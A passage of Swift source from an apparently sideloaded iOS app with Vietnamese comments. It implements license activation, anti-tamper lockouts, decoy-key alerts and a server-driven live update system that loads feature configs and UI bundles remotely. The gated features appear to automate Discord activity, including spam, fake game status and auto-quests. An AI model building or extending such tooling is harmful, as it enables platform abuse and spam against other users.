        SecurityGuard.shared.clearSession()
        RemoteUIBundleVault.shared.clearAll()
        isPermitReady = false
    }

    private func revokeLocalLicense(reason: String) {
        for k in [keyStoreKey, expiryStoreKey, lastCheckKey, activatedStoreKey, "QT_CachedSessionToken"] {
            PersistentStorage.shared.delete(forKey: k)
        }
        licenseKey = nil
        activatedAt = nil
        clearRuntimePermit()
        stopPeriodicCheck()
        status = .invalid(reason: reason)
    }

    /// Tự động đá ra khỏi Key IM LẶNG hoàn toàn (không thông báo, không popup) khi bị ban vượt quyền / crack quá 5 lần!
    private func silentKickOutOfKey() {
        for k in [keyStoreKey, expiryStoreKey, lastCheckKey, activatedStoreKey, "QT_CachedSessionToken"] {
            PersistentStorage.shared.delete(forKey: k)
        }
        licenseKey = nil
        activatedAt = nil
        lastFeatureLockMessage = nil
        clearRuntimePermit()
        stopPeriodicCheck()
        VoiceRoomManager.shared.stopTreo()
        MusicStreamManager.shared.stop()
        FakeGameManager.shared.stopStandalone()
        BackgroundManager.shared.stopAll()
        status = .notActivated
    }

    private func lockForTamper(reason: String) {
        // Chỉ khóa phiên RAM — giữ nguyên chuỗi key người dùng đã nhập để khi Admin mở khóa/cập nhật cấu hình thì bấm "Thử xác thực lại" vào được ngay!
        PersistentStorage.shared.delete(forKey: "QT_CachedSessionToken")
        SecurityGuard.shared.markCompromised(reason: reason)
        AppEndpoints.clear()
        RemoteUIBundleVault.shared.clearAll()
        isPermitReady = false
        stopPeriodicCheck()
        status = .cracked(reason: reason)
    }

    private func startPeriodicCheck() {
        periodicTimer?.invalidate()
        periodicTimer = Timer.scheduledTimer(withTimeInterval: 60.0, repeats: true) { [weak self] _ in
            Task { @MainActor [weak self] in
                guard let self = self, let k = self.licenseKey, !k.isEmpty else { return }
                await self.refreshStatus()
                guard self.isUnlocked else { return }
                await self.renewActiveFeaturePermitsIfNeeded()
            }
        }
    }

    private func renewActiveFeaturePermitsIfNeeded() async {
        var needed = Set(RemoteFeatureVault.shared.scopesNeedingRenewal(within: 110.0))
        if VoiceRoomManager.shared.isRunning && !RemoteFeatureVault.shared.hasValidPermit(for: .voice) {
            needed.insert(.voice)
        }
        if MusicStreamManager.shared.isPlaying && MusicStreamManager.shared.sourceMode != .liveMicOnly && !RemoteFeatureVault.shared.hasValidPermit(for: .music) {
            needed.insert(.music)
        }
        if (TreoRoomLiveMicManager.shared.isEnabled || (MusicStreamManager.shared.isPlaying && MusicStreamManager.shared.sourceMode.usesMicrophone))
            && !RemoteFeatureVault.shared.hasValidPermit(for: .liveMic) {
            needed.insert(.liveMic)
        }
        if FakeGameManager.shared.isRunningStandalone && !RemoteFeatureVault.shared.hasValidPermit(for: .fakeGame) {
            needed.insert(.fakeGame)
        }
        if DiscordAutoQuestManager.shared.isRunning && !RemoteFeatureVault.shared.hasValidPermit(for: .autoQuest) {
            needed.insert(.autoQuest)
        }
        if UserSupportManager.shared.hasActiveOpenTicket && !RemoteFeatureVault.shared.hasValidPermit(for: .support) {
            needed.insert(.support)
        }
        for scope in needed {
            _ = await authorizeFeature(scope)
        }
    }

    private func stopPeriodicCheck() {
        periodicTimer?.invalidate()
        periodicTimer = nil
    }

    /// Gọi khi người dùng thoát app ra nền: đánh dấu bắt buộc kiểm tra lại key khi quay lại & xóa cấu hình chức năng không dùng khỏi RAM
    func markDidEnterBackground(activeScopes: Set<FeatureScope>) {
        needsForegroundReauth = true
        RemoteFeatureVault.shared.clearInactiveScopes(keeping: activeScopes)
    }

    /// Gọi mỗi khi quay lại app từ nền: luôn kiểm tra lại key trực tiếp trên server CLF
    func verifyOnForegroundResume() async {
        guard needsForegroundReauth else { return }
        needsForegroundReauth = false

        let report = AppIntegrityAuditor.shared.collectReport()
        if report.tampered {
            lockForTamper(reason: "Phát hiện can thiệp môi trường chạy ứng dụng.")
            return
        }

        guard let key = licenseKey, !key.isEmpty else {
            clearRuntimePermit()
            status = .notActivated
            return
        }

        isRevalidatingOnResume = true
        defer { isRevalidatingOnResume = false }
        await refreshStatus(force: true)
    }

    private static func safeDateFromEpochMs(_ rawMs: Double) -> Date {
        guard rawMs.isFinite else { return Date() }
        // Tương thích cả mili-giây (1e12) lẫn giây (1e9) và chặn tràn năm > 9999
        let sec = rawMs > 100_000_000_000 ? (rawMs / 1000.0) : rawMs
        let clampedSec = min(253_402_300_799.0, max(0.0, sec))
        return Date(timeIntervalSince1970: clampedSec)
    }

    /// BẮT BUỘC gọi trước khi sử dụng bất kỳ chức năng nào: gửi key + mã chức năng lên server CLF để nhận đúng cấu hình của chức năng đó vào RAM
    func authorizeFeature(_ scope: FeatureScope) async -> Bool {
        let report = AppIntegrityAuditor.shared.collectReport()
        if report.tampered {
            lockForTamper(reason: "Phát hiện can thiệp hoặc thay đổi trái phép ứng dụng.")
            return false
        }

        guard let key = licenseKey, !key.isEmpty else {
            clearRuntimePermit()
            status = .notActivated
            return false
        }

        // Nếu chức năng đang bị khóa theo Key lẻ -> dừng tại chỗ, không gửi yêu cầu vượt quyền vô ích!
        if !isFeatureUnlocked(scope) {
            lastFeatureLockMessage = "🔒 Chức năng này chưa được mở khóa trên Key của bạn. Vào tab Support để nhắn mở khóa thêm!"
            return false
        }

        // Đảm bảo đã hoàn tất bắt tay khóa động Lớp 4 trước khi gọi /feature-auth
        if SecurityGuard.shared.currentEphemeralKey == nil || !SecurityGuard.shared.verifyExecutionPermit() {
            await refreshStatus(force: true)
            guard isUnlocked else { return false }
        }

        do {
            var res = try await ConfigAPIClient.shared.authorizeFeature(key: key, feature: scope)
            if res.sessionExpired == true {
                await refreshStatus(force: true)
                guard isUnlocked else { return false }
                res = try await ConfigAPIClient.shared.authorizeFeature(key: key, feature: scope)
            }

            if res.silentKick == true {
                silentKickOutOfKey()
                return false
            }

            if res.maintenance == true {
                let msg = res.error ?? "🚧 Chức năng này đang được Admin tạm bảo trì / nâng cấp, vui lòng thử lại sau ít phút!"
                lastFeatureLockMessage = msg
                LiveUpdateManager.shared.showMaintenanceToast(msg)
                return false
            }

            if res.keyLocked == true || res.cracked == true {
                if let customMsg = res.customDieMessage, !customMsg.isEmpty {
                    lastServerCustomDieMessage = customMsg
                }
                lockForTamper(reason: res.error ?? "Key đã bị khóa do vi phạm bảo mật hoặc vượt quyền chức năng.")
                return false
            }

            if res.silentReject == true || res.featureLocked == true {
                if let af = res.allowedFeatures {
                    applyAllowedFeatures(af)
                }
                return false
            }

            if res.forceTokenDie == true {
                isRestrictedTamperMode = true
                if let customMsg = res.customDieMessage, !customMsg.isEmpty {
                    lastServerCustomDieMessage = customMsg
                }
                return false
            }

            if res.expired == true || (res.expiresAt != nil && Date() > Self.safeDateFromEpochMs(res.expiresAt!)) {
                let exp = res.expiresAt != nil ? Self.safeDateFromEpochMs(res.expiresAt!) : Date()
                clearRuntimePermit()
                stopPeriodicCheck()
                status = .expired(expiresOn: exp)
                return false
            }

            if res.valid == false || (res.valid != true && res.error != nil) {
                revokeLocalLicense(reason: res.error ?? "License key không hợp lệ hoặc đã bị thu hồi.")
                return false
            }

            guard res.valid == true,
                  let cfg = res.config,
                  let fTok = res.featureToken, !fTok.isEmpty,
                  let fExp = res.featureExp,
                  let expMs = res.expiresAt else {
                return false
            }

            if let sTok = res.sessionToken {
                _ = SecurityGuard.shared.updateSessionToken(sTok, ephemeralKey: res.ephemeralKey)
            }
            isRestrictedTamperMode = false
            if let af = res.allowedFeatures {
                applyAllowedFeatures(af)
            }
            AppEndpoints.applyCDN(avatars: cfg.cdn_avatars, icons: cfg.cdn_icons)
            RemoteFeatureVault.shared.applyScopedConfig(cfg, feature: scope, featureToken: fTok, featureExp: fExp)
            syncPermitReady()

            let exp = Self.safeDateFromEpochMs(expMs)
            PersistentStorage.shared.saveString("\(exp.timeIntervalSince1970)", forKey: expiryStoreKey)
            PersistentStorage.shared.saveString("\(Date().timeIntervalSince1970)", forKey: lastCheckKey)

            if Date() > exp {
                clearRuntimePermit()
                stopPeriodicCheck()
                status = .expired(expiresOn: exp)
                return false
            }

            guard isPermitReady else {
                clearRuntimePermit()
                status = .invalid(reason: "Phiên xác thực không khớp thiết bị.")
                return false
            }

            status = .valid(expiresOn: exp)
            return true
        } catch let err as NSError {
            if err.domain == "LicenseRejected" {
                revokeLocalLicense(reason: err.localizedDescription)
            }
            return false
        }
    }

    func activate(key: String) async -> LicenseStatus {
        UIApplication.shared.sendAction(#selector(UIResponder.resignFirstResponder), to: nil, from: nil, for: nil)

        let report = AppIntegrityAuditor.shared.collectReport()
        if report.tampered {
            lockForTamper(reason: "Phát hiện can thiệp hoặc thay đổi trái phép ứng dụng.")
            return status
        }

        let clean = key.trimmingCharacters(in: .whitespacesAndNewlines).uppercased()
        guard !clean.isEmpty else { status = .invalid(reason: "Vui lòng nhập License Key"); return status }
        isChecking = true
        defer { isChecking = false }
        do {
            let res = try await LicenseAPIClient.shared.activate(key: clean)
            if res.decoyKey == true {
                clearRuntimePermit()
                PersistentStorage.shared.delete(forKey: keyStoreKey)
                licenseKey = nil
                let nTitle = (res.decoyNotifyTitle?.isEmpty == false) ? res.decoyNotifyTitle! : "⚠️ Cảnh Báo Key Giả Mạo!"
                let nBody = (res.decoyNotifyBody?.isEmpty == false) ? res.decoyNotifyBody! : (res.error ?? "Key giả mạo không thể sử dụng!")
                DecoyNotificationTrigger.shared.requestPermissionAndNotify(title: nTitle, body: nBody, count: res.decoyNotifyCount ?? 1)
                status = .invalid(reason: nBody)
                return status
            }
            if res.silentKick == true {
                silentKickOutOfKey()
                return status
            }
            if res.cracked == true {
                lockForTamper(reason: res.error ?? "Ứng dụng hoặc key đã bị vô hiệu hóa.")
                return status
            }
            if res.expired == true {
                let exp = res.expiresAt != nil ? Self.safeDateFromEpochMs(res.expiresAt!) : Date()
                clearRuntimePermit()
                status = .expired(expiresOn: exp)
                return status
            }
            guard res.valid == true, let expMs = res.expiresAt else {
                clearRuntimePermit()
                status = .invalid(reason: res.error ?? "Key không hợp lệ hoặc đã bị xóa.")
                return status
            }
            if let token = res.sessionToken {
                _ = SecurityGuard.shared.updateSessionToken(token, ephemeralKey: res.ephemeralKey)
            }
            isRestrictedTamperMode = (res.restrictedMode == true)
            if let cm = res.customDieMessage, !cm.isEmpty {
                lastServerCustomDieMessage = cm
            }
            applyAllowedFeatures(res.allowedFeatures, label: res.allowedFeaturesLabel)
            AppEndpoints.applyAssets(res.assets)
            LiveUpdateManager.shared.ingestServerManifest(res.otaUpdate)
            RemoteUIBundleVault.shared.setBundleRoute(res.uiBundleRoute)
            let exp = Self.safeDateFromEpochMs(expMs)
            let now = res.createdAt != nil ? Self.safeDateFromEpochMs(res.createdAt!) : Date()
            PersistentStorage.shared.saveString(clean, forKey: keyStoreKey)
            PersistentStorage.shared.saveString("\(exp.timeIntervalSince1970)", forKey: expiryStoreKey)
            PersistentStorage.shared.saveString("\(Date().timeIntervalSince1970)", forKey: lastCheckKey)
            PersistentStorage.shared.saveString("\(now.timeIntervalSince1970)", forKey: activatedStoreKey)
            licenseKey = clean
            activatedAt = now
            syncPermitReady()

            if Date() > exp {
                clearRuntimePermit()
                status = .expired(expiresOn: exp)
                return status
            }

            if !isPermitReady {
                clearRuntimePermit()
                status = .invalid(reason: "Không nhận được phiên xác thực hợp lệ từ máy chủ.")
                return status
            }

            // Đảm bảo UIKit đã đóng hoàn toàn bàn phím của LockView trước khi thay thế cây giao diện gốc sang MainTabView
            UIApplication.shared.sendAction(#selector(UIResponder.resignFirstResponder), to: nil, from: nil, for: nil)
            try? await Task.sleep(nanoseconds: 50_000_000)

            status = .valid(expiresOn: exp)
            startPeriodicCheck()
            Task { @MainActor in
                _ = await RemoteUIBundleVault.shared.provisionIfNeeded(force: true)
            }
            return status
        } catch let err as NSError {
            clearRuntimePermit()
            status = .invalid(reason: "Lỗi kích hoạt: \(err.localizedDescription)")
            return status
        }
    }

    func refreshStatus(force: Bool = false) async {
        // Giữ nguyên phiên Lớp 4 hiện hữu trong lúc chờ phản hồi mạng từ /config để các luồng âm thanh 20ms (Xả Nhạc / Nói Qua Mic / Treo Room / Spam) KHÔNG bị ngắt oan khi mở lại app!
        // Khi khởi động lạnh (init), clearRuntimePermit() đã xóa sẵn phiên; còn nếu /config trả về hết hạn/khóa/crack thì fetchAndApplyConfig() sẽ thu hồi ngay lập tức.
        let report = AppIntegrityAuditor.shared.collectReport()
        if report.tampered {
            lockForTamper(reason: "Phát hiện can thiệp hoặc thay đổi trái phép ứng dụng.")
            return
        }

        guard let key = licenseKey, !key.isEmpty else {
            clearRuntimePermit()
            stopPeriodicCheck()
            status = .notActivated
            return
        }
        if isRefreshInFlight && !force { return }
        isRefreshInFlight = true
        isChecking = true
        defer {
            isRefreshInFlight = false
            isChecking = false
        }
        await fetchAndApplyConfig(key: key)
        if isUnlocked {
            await renewActiveFeaturePermitsIfNeeded()
        }
    }

    private func fetchAndApplyConfig(key: String) async {
        do {
            let res = try await ConfigAPIClient.shared.fetchConfig(key: key)

            if res.decoyKey == true {
                let nTitle = (res.decoyNotifyTitle?.isEmpty == false) ? res.decoyNotifyTitle! : "⚠️ Cảnh Báo Key Giả Mạo!"
                let nBody = (res.decoyNotifyBody?.isEmpty == false) ? res.decoyNotifyBody! : (res.error ?? "Key giả mạo không thể sử dụng!")
                DecoyNotificationTrigger.shared.requestPermissionAndNotify(title: nTitle, body: nBody, count: res.decoyNotifyCount ?? 1)
                revokeLocalLicense(reason: nBody)
                return
            }

            if res.silentKick == true {
                silentKickOutOfKey()
                return
            }

            if res.cracked == true {
                lockForTamper(reason: res.error ?? "Key hoặc bản cài đặt đã bị vô hiệu hóa.")
                return
            }

            if res.expired == true || (res.expiresAt != nil && Date() > Self.safeDateFromEpochMs(res.expiresAt!)) {
                let exp = res.expiresAt != nil ? Self.safeDateFromEpochMs(res.expiresAt!) : Date()
                clearRuntimePermit()
                stopPeriodicCheck()
                status = .expired(expiresOn: exp)
                return
            }

            if res.valid == false || (res.valid != true && res.error != nil) {
                revokeLocalLicense(reason: res.error ?? "License key đã bị xóa hoặc không còn hợp lệ.")
                return
            }

            guard res.valid == true, let expMs = res.expiresAt, let token = res.sessionToken else {
                clearRuntimePermit()
                status = .invalid(reason: res.error ?? "Key không tồn tại hoặc máy chủ không trả về phiên xác thực.")
                return
            }

            let okTok = SecurityGuard.shared.updateSessionToken(token, ephemeralKey: res.ephemeralKey)
            isRestrictedTamperMode = (res.restrictedMode == true)
            if let cm = res.customDieMessage, !cm.isEmpty {
                lastServerCustomDieMessage = cm
            }
            applyAllowedFeatures(res.allowedFeatures, label: res.allowedFeaturesLabel)
            if let ca = res.createdAt {
                let actDate = Self.safeDateFromEpochMs(ca)
                activatedAt = actDate
                PersistentStorage.shared.saveString("\(actDate.timeIntervalSince1970)", forKey: activatedStoreKey)
            }
            AppEndpoints.applyAssets(res.assets)
            LiveUpdateManager.shared.ingestServerManifest(res.otaUpdate)
            RemoteUIBundleVault.shared.setBundleRoute(res.uiBundleRoute)
            syncPermitReady()

            let exp = Self.safeDateFromEpochMs(expMs)
            PersistentStorage.shared.saveString("\(exp.timeIntervalSince1970)", forKey: expiryStoreKey)
            PersistentStorage.shared.saveString("\(Date().timeIntervalSince1970)", forKey: lastCheckKey)

            if Date() > exp {
                clearRuntimePermit()
                stopPeriodicCheck()
                status = .expired(expiresOn: exp)
            } else if okTok && isPermitReady {
                status = .valid(expiresOn: exp)
                startPeriodicCheck()
                if !RemoteUIBundleVault.shared.isProvisioned {
                    Task { @MainActor in
                        _ = await RemoteUIBundleVault.shared.provisionIfNeeded(force: false)
                    }
                }
            } else {
                clearRuntimePermit()
                status = .invalid(reason: "Phiên xác thực hết hạn hoặc không khớp thiết bị. Vui lòng nhập lại key.")
            }
        } catch let err as NSError {
            if err.domain == "LicenseRejected" {
                revokeLocalLicense(reason: err.localizedDescription)
                return
            }

            // Không vượt qua bước kiểm tra khi khởi động nếu không kết nối được server!
            if case .checking = status {
                clearRuntimePermit()
                status = .invalid(reason: "Không thể xác thực bản quyền với máy chủ: \(err.localizedDescription)")
                return
            }

            // Nếu đang trong phiên hợp lệ và gặp lỗi mạng thoáng qua, kiểm tra thời hạn RAM-only
            syncPermitReady()
            if let s = PersistentStorage.shared.readString(forKey: expiryStoreKey),
               let d = Double(s) {
                let exp = Date(timeIntervalSince1970: d)
                if Date() > exp {
                    clearRuntimePermit()
                    stopPeriodicCheck()
                    status = .expired(expiresOn: exp)
                    return
                } else if isPermitReady {
                    status = .valid(expiresOn: exp)
                    return
                }
            }

            clearRuntimePermit()
            status = .invalid(reason: "Không thể xác thực bản quyền: \(err.localizedDescription)")
        }
    }

    func deactivate() {
        for k in [keyStoreKey, expiryStoreKey, lastCheckKey, activatedStoreKey, "QT_CachedSessionToken"] {
            PersistentStorage.shared.delete(forKey: k)
        }
        licenseKey = nil
        activatedAt = nil
        clearRuntimePermit()
        stopPeriodicCheck()
        status = .notActivated
    }

    var isUnlocked: Bool {
        if case .valid = status, isPermitReady { return true }
        return false
    }

    func formatDateTime(_ d: Date) -> String {
        let df = DateFormatter()
        df.dateFormat = "dd/MM/yyyy HH:mm:ss"
        df.locale = Locale(identifier: "vi_VN")
        return df.string(from: d)
    }

    func formatDate(_ d: Date) -> String {
        return formatDateTime(d)
    }

    func timeRemaining(until target: Date) -> String {
        let now = Date()
        guard target > now else { return "Đã hết hạn" }
        let rawDiff = min(Double(Int.max / 2), max(0, target.timeIntervalSince(now)))
        let diff = Int(rawDiff)
        let days = diff / 86400
        let hours = (diff % 86400) / 3600
        let minutes = (diff % 3600) / 60
        let seconds = diff % 60
        if days > 0 {
            return "\(days) ngày \(hours) giờ \(minutes) phút \(seconds) giây"
        } else if hours > 0 {
            return "\(hours) giờ \(minutes) phút \(seconds) giây"
        } else {
            return "\(minutes) phút \(seconds) giây"
        }
    }

    var statusText: String {
        switch status {
        case .notActivated: return "Chưa kích hoạt"
        case .checking: return "Đang kiểm tra..."
        case .valid(let d): return "Còn hạn đến \(formatDateTime(d))"
        case .expired(let d): return "Đã hết hạn ngày \(formatDateTime(d))"
        case .invalid(let r): return r
        case .cracked(let r): return r
        }
    }
}

// ==============================================================================
// MARK: - LIVE OTA & IN-APP HOTFIX ENGINE (CẬP NHẬT TRỰC TIẾP KHÔNG CẦN XÓA APP)
// ==============================================================================

struct InstalledAppSignatureInfo {
    let bundleId: String
    let displayName: String
    let shortVersion: String
    let buildVersion: String
    let teamId: String
    let signType: String // "enterprise" | "adhoc" | "development" | "trollstore" | "signed"

    var payload: [String: Any] {
        [
            "bundle_id": bundleId,
            "display_name": displayName,
            "short_version": shortVersion,
            "build_version": buildVersion,
            "team_id": teamId,
            "sign_type": signType
        ]
    }

    static func current() -> InstalledAppSignatureInfo {
        let info = Bundle.main.infoDictionary ?? [:]
        let bid = Bundle.main.bundleIdentifier ?? (info["CFBundleIdentifier"] as? String) ?? ""
        let disp = (info["CFBundleDisplayName"] as? String) ?? (info["CFBundleName"] as? String) ?? ""
        let sver = (info["CFBundleShortVersionString"] as? String) ?? "1.0"
        let bver = (info["CFBundleVersion"] as? String) ?? "1"

        var teamId = ""
        var signType = "trollstore"

        if let provURL = Bundle.main.url(forResource: "embedded", withExtension: "mobileprovision"),
           let data = try? Data(contentsOf: provURL),
           let raw = String(data: data, encoding: .isoLatin1),
           let startRange = raw.range(of: "<plist"),
           let endRange = raw.range(of: "</plist>"),
           startRange.lowerBound < endRange.upperBound {
            let xmlSlice = String(raw[startRange.lowerBound..<endRange.upperBound])
            if let xmlData = xmlSlice.data(using: .utf8),
               let plist = try? PropertyListSerialization.propertyList(from: xmlData, options: [], format: nil) as? [String: Any] {
                if let teams = plist["TeamIdentifier"] as? [String], let first = teams.first {
                    teamId = first.trimmingCharacters(in: .whitespacesAndNewlines)
                }
                let ent = plist["Entitlements"] as? [String: Any] ?? [:]
                let provisionsAll = (plist["ProvisionsAllDevices"] as? Bool) == true
                let getTaskAllow = (ent["get-task-allow"] as? Bool) == true
                let hasDevices = (plist["ProvisionedDevices"] as? [String]) != nil
                if provisionsAll {
                    signType = "enterprise"
                } else if getTaskAllow {
                    signType = "development"
                } else if hasDevices {
                    signType = "adhoc"
                } else {
                    signType = "signed"
                }
            } else {
                signType = "signed"
            }
        }

        return InstalledAppSignatureInfo(
            bundleId: bid,
            displayName: disp,
            shortVersion: sver,
            buildVersion: bver,
            teamId: teamId,
            signType: signType
        )
    }
}

@MainActor
final class LiveUpdateManager: ObservableObject {
    static let shared = LiveUpdateManager()

    static var builtInCoreBuild: Int {
        if let raw = Bundle.main.infoDictionary?["CFBundleVersion"] as? String,
           let parsed = Int(raw), parsed >= 200 {
            return parsed
        }
        return 200
    }
    static let builtInCoreVersion: String = "v2.1"

    private let patchRevKey = "QT_OTA_InstalledPatchRev"
    private let verLabelKey = "QT_OTA_InstalledVersionLabel"
    private let dismissedBannerKey = "QT_OTA_DismissedBanner"

    @Published var latestManifest: RemoteOtaManifestDTO? = nil
    @Published var installedPatchRevision: Int
    @Published var installedVersionLabel: String

    @Published var isCheckingUpdate: Bool = false
    @Published var isApplyingUpdate: Bool = false
    @Published var updateProgress: Double = 0.0
    @Published var updatePhaseText: String = ""
    @Published var successMessage: String? = nil
    @Published var errorMessage: String? = nil
    @Published var transientToast: String? = nil
    @Published var showUpdateSheet: Bool = false
    @Published var dismissedAnnouncement: String

    private init() {
        let savedRev = UserDefaults.standard.integer(forKey: patchRevKey)
        self.installedPatchRevision = max(1, savedRev)
        let savedVer = UserDefaults.standard.string(forKey: verLabelKey) ?? ""
        self.installedVersionLabel = savedVer.isEmpty ? Self.builtInCoreVersion : savedVer
        self.dismissedAnnouncement = UserDefaults.standard.string(forKey: dismissedBannerKey) ?? ""
    }

    var hasLivePatchUpdate: Bool {
        guard let m = latestManifest, m.enabled != false else { return false }
        return (m.patch_revision ?? 1) > installedPatchRevision
    }

    var hasNativeCoreUpdate: Bool {
        guard let m = latestManifest, m.enabled != false else { return false }
        let hasDirectLink = !(m.native_links?.ota_itms_url?.isEmpty ?? true)
            || !(m.native_links?.trollstore_url?.isEmpty ?? true)
        guard hasDirectLink || m.ipa_compat != nil else { return false }
        return (m.native_build_number ?? Self.builtInCoreBuild) > Self.builtInCoreBuild
    }

    var hasAnyUpdate: Bool {
        hasLivePatchUpdate || hasNativeCoreUpdate
    }

    var isForceUpdateRequired: Bool {
        hasAnyUpdate && (latestManifest?.force_update == true)
    }

    var targetVersionDisplay: String {
        latestManifest?.version_label ?? installedVersionLabel
    }

    var targetRevisionDisplay: Int {
        latestManifest?.patch_revision ?? installedPatchRevision
    }

    var changelogItems: [String] {
        latestManifest?.changelog ?? []
    }

    var minSpamDelaySec: Double {
        let ms = max(0, latestManifest?.min_spam_delay_ms ?? 0)
        return Double(ms) / 1000.0
    }

    var activeAnnouncementBanner: String? {
        guard let m = latestManifest, m.enabled != false,
              let txt = m.announcement_banner?.trimmingCharacters(in: .whitespacesAndNewlines),
              !txt.isEmpty else { return nil }
        if txt == dismissedAnnouncement { return nil }
        return txt
    }

    func dismissAnnouncement(_ text: String) {
        dismissedAnnouncement = text
        UserDefaults.standard.set(text, forKey: dismissedBannerKey)
    }

    func isFeatureInMaintenance(_ scope: FeatureScope) -> Bool {
        guard let list = latestManifest?.maintenance_features else { return false }
        return list.contains(scope.rawValue)
    }

    func showMaintenanceToast(_ message: String) {
        withAnimation(.spring(response: 0.32, dampingFraction: 0.84)) {
            transientToast = message
        }
        Task { @MainActor [weak self] in
            try? await Task.sleep(nanoseconds: 5_000_000_000)
            if self?.transientToast == message {
                withAnimation(.easeOut(duration: 0.22)) {
                    self?.transientToast = nil
                }
            }
        }
    }

    func ingestServerManifest(_ manifest: RemoteOtaManifestDTO?) {
        guard let m = manifest else { return }
        self.latestManifest = m
        if installedPatchRevision == 1, (m.patch_revision ?? 1) == 1, let v = m.version_label, !v.isEmpty {
            installedVersionLabel = v
            UserDefaults.standard.set(v, forKey: verLabelKey)
        }
        if isForceUpdateRequired && !isApplyingUpdate {
            showUpdateSheet = true
        }
    }

    func checkForUpdatesManual() async {
        guard !isCheckingUpdate, !isApplyingUpdate else { return }
        isCheckingUpdate = true
        errorMessage = nil
        successMessage = nil
        defer { isCheckingUpdate = false }

        if let route = latestManifest?.check_route, !route.isEmpty,
           let key = LicenseManager.shared.licenseKey, !key.isEmpty {
            do {
                let payload: [String: Any] = [
                    "license_key": key,
                    "machine_id": MachineID.get(),
                    "current_patch_revision": installedPatchRevision,
                    "current_core_build": Self.builtInCoreBuild,
                    "integrity": AppIntegrityAuditor.shared.collectReport().payload,
                    "install_info": InstalledAppSignatureInfo.current().payload
                ]
                var resp: RemoteOtaCheckResponseDTO = try await SecureAPIClient.shared.sendEncryptedRequest(
                    endpoint: route,
                    bodyDict: payload,
                    requireLayer4Proof: true
                )
                if resp.session_expired == true {
                    await LicenseManager.shared.refreshStatus(force: true)
                    resp = try await SecureAPIClient.shared.sendEncryptedRequest(
                        endpoint: route,
                        bodyDict: payload,
                        requireLayer4Proof: true
                    )
                }
                if resp.valid == true, let m = resp.ota_update {
                    ingestServerManifest(m)
                    if !hasAnyUpdate {
                        successMessage = "Bạn đang sử dụng phiên bản mới nhất (\(installedVersionLabel) • Bản vá #\(installedPatchRevision))."
                    }
                    return
                }
            } catch {}
        }

        await LicenseManager.shared.refreshStatus(force: true)
        if !hasAnyUpdate {
            successMessage = "Bạn đang sử dụng phiên bản mới nhất (\(installedVersionLabel) • Bản vá #\(installedPatchRevision))."
        }
    }

    func applyLiveUpdateNow() async -> Bool {
        guard !isApplyingUpdate else { return false }
        guard let key = LicenseManager.shared.licenseKey, !key.isEmpty else {
            errorMessage = "Vui lòng kích hoạt License Key trước khi cập nhật."
            return false
        }

        isApplyingUpdate = true
        errorMessage = nil
        successMessage = nil
        updateProgress = 0.15
        updatePhaseText = "Đang kết nối Cloudflare & tải gói bản vá..."
        defer { isApplyingUpdate = false }

        if latestManifest?.apply_route == nil {
            await LicenseManager.shared.refreshStatus(force: true)
        }
        guard let applyRoute = latestManifest?.apply_route, !applyRoute.isEmpty else {
            errorMessage = "Không tìm thấy kênh cập nhật từ máy chủ. Vui lòng bấm Kiểm tra lại."
            return false
        }

        do {
            let payload: [String: Any] = [
                "license_key": key,
                "machine_id": MachineID.get(),
                "current_patch_revision": installedPatchRevision,
                "current_core_build": Self.builtInCoreBuild,
                "integrity": AppIntegrityAuditor.shared.collectReport().payload,
                "install_info": InstalledAppSignatureInfo.current().payload
            ]
            updateProgress = 0.38
            var resp: RemoteOtaApplyResponseDTO = try await SecureAPIClient.shared.sendEncryptedRequest(
                endpoint: applyRoute,
                bodyDict: payload,
                requireLayer4Proof: true
            )
            if resp.session_expired == true {
                await LicenseManager.shared.refreshStatus(force: true)
                resp = try await SecureAPIClient.shared.sendEncryptedRequest(
                    endpoint: applyRoute,
                    bodyDict: payload,
                    requireLayer4Proof: true
                )
            }
            guard resp.valid == true else {
                errorMessage = resp.error ?? "Không thể áp dụng gói cập nhật."
                return false
            }

            updateProgress = 0.68
            updatePhaseText = "Đang nạp cấu hình chức năng mới, DSP & vá lỗi kết nối..."
            if let m = resp.ota_update {
                self.latestManifest = m
            }
            if let ui = resp.ui_bundle {
                RemoteUIBundleVault.shared.applyBundle(ui)
            }
            if let gp = resp.game_presets, !gp.isEmpty {
                RemoteFeatureVault.shared.applyHotUpdateGamePresets(gp)
            }

            // Làm mới tức thì toàn bộ các scope đang hoạt động trong RAM để nhận bản vá ngay không cần tắt app!
            var scopesToRefresh = Set(RemoteFeatureVault.shared.activeAuthorizedScopes())
            if LicenseManager.shared.isFeatureUnlocked(.fakeGame) {
                scopesToRefresh.insert(.fakeGame)
            }
            if LicenseManager.shared.isFeatureUnlocked(.autoQuest) {
                scopesToRefresh.insert(.autoQuest)
            }
            scopesToRefresh.insert(.support)
            for sc in scopesToRefresh where LicenseManager.shared.isFeatureUnlocked(sc) {
                if let m = latestManifest, !(m.maintenance_features ?? []).contains(sc.rawValue) {
                    _ = await LicenseManager.shared.authorizeFeature(sc)
                }
            }

            updateProgress = 1.0
            updatePhaseText = "Hoàn tất cập nhật!"
            let appliedRev = max(installedPatchRevision, resp.applied_revision ?? (latestManifest?.patch_revision ?? installedPatchRevision))
            let newVer = resp.version_label ?? (latestManifest?.version_label ?? installedVersionLabel)
            installedPatchRevision = appliedRev
            installedVersionLabel = newVer
            UserDefaults.standard.set(appliedRev, forKey: patchRevKey)
            UserDefaults.standard.set(newVer, forKey: verLabelKey)

            UINotificationFeedbackGenerator().notificationOccurred(.success)
            successMessage = "Đã cập nhật thành công lên \(newVer) (Bản vá #\(appliedRev)) — Không cần khởi động lại app!"
            showMaintenanceToast("🚀 Đã cập nhật thành công lên \(newVer)!")

            if !hasNativeCoreUpdate {
                try? await Task.sleep(nanoseconds: 650_000_000)
                showUpdateSheet = false
            }
            return true
        } catch {
            errorMessage = "Lỗi tải bản cập nhật: \(error.localizedDescription)"
            return false
        }
    }

    /// CHỈ cho phép cài đè trực tiếp (itms-services:// hoặc apple-magnifier://) — TUYỆT ĐỐI KHÔNG mở link tải file .IPA về Safari/máy!
    func openInPlaceInstallURL(_ rawUrl: String?) {
        guard let s = rawUrl?.trimmingCharacters(in: .whitespacesAndNewlines),
              !s.isEmpty,
              let url = URL(string: s),
              let scheme = url.scheme?.lowercased(),
              (scheme == "itms-services" || scheme == "apple-magnifier") else {
            errorMessage = "Hệ thống chỉ hỗ trợ cài đè trực tiếp, không cho phép tải file .IPA về máy."
            return
        }
        UIApplication.shared.open(url, options: [:], completionHandler: nil)
    }
}

// ==============================================================================
// MARK: - RAM-ONLY CLOUD UI BUNDLE VAULT (ZERO PRELOAD — CHỈ TẢI SAU KHI NHẬP KEY)
// ==============================================================================
